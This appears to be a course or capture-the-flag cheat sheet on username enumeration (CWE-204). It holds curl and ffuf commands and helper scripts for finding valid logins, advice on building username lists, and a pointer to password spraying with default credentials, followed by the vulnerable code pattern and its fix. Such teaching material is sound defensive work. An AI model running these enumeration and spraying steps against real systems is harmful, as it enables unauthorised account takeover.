# User enumeration (CWE-204)

**Signs**: login/register/reset responds differently for unknown user vs. wrong password —
message, status, size, redirect, or **timing**. Hint "wrong name gets a no".

## 1. Compare two requests
```bash
curl -s -d 'emp_id=nosuchuser&password=x' $T/login | grep -iE 'error|invalid|no such|incorrect'
curl -s -d 'emp_id=admin&password=x'      $T/login | grep -iE 'error|invalid|no such|incorrect'
```
Also compare `-w '%{http_code} %{size_download} %{time_total}'`.

## 2. Build candidate usernames
- Public pages: team lists, authors, footer emails (`postmaster@`), "contact" pages, `/about`.
- Stated format: "first initial + last name, lowercase" → `Priya Natarajan` → `pnatarajan`.
  `python scripts/auth/username_gen.py "Priya Natarajan" "John Smith"` prints common formats.
- Generic: `wordlists/usernames/top-usernames-shortlist.txt`, `names.txt`.

## 3. Enumerate
```bash
ffuf -u $T/login -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
     -d 'emp_id=FUZZ&password=x' -w users.txt -fr 'No such employee'
python scripts/auth/user_enum.py $T/login --user-field emp_id --pass-field password \
     -U users.txt --invalid-text 'No such employee'
```
Same idea on `/register` ("username taken") and `/forgot` ("email sent" vs "unknown").

## 4. Then
Valid users + one common/default password each (spraying) → [default-creds](default-creds.md) /
[brute-force](brute-force.md).

Seen in: midterm `mt3` (Loans: `admin` → "Unknown user.", `manager` → "Bad password."; then SQLi in the same
field → [auth-bypass](../06-sqli/auth-bypass.md)), `auth10` (PeopleFirst HR: "No such employee ID." vs "Incorrect password." → `pnatarajan`
with onboarding default `admin123`).

## Why it happens
The app answers differently for "user doesn't exist" and "wrong password" (message, status, length,
timing, or the reset/registration form says "email not found"). That lets an attacker build a list of
valid usernames and then attack only those.
```python
u = User.get(name)
if not u: return "No such employee ID."          # vs
if not u.check(pw): return "Incorrect password."
```

## Fix
- One generic message ("Invalid credentials") and the same status/length; do the password hash even
  for unknown users (same timing); "If the account exists, we sent an email".
- Rate limiting on login/reset/registration.

**Explain it (exam)**: "Username enumeration via observable response discrepancy (CWE-204): different
error messages reveal which IDs exist, narrowing the brute force to real accounts. Fix: identical
responses and timing for all failures."
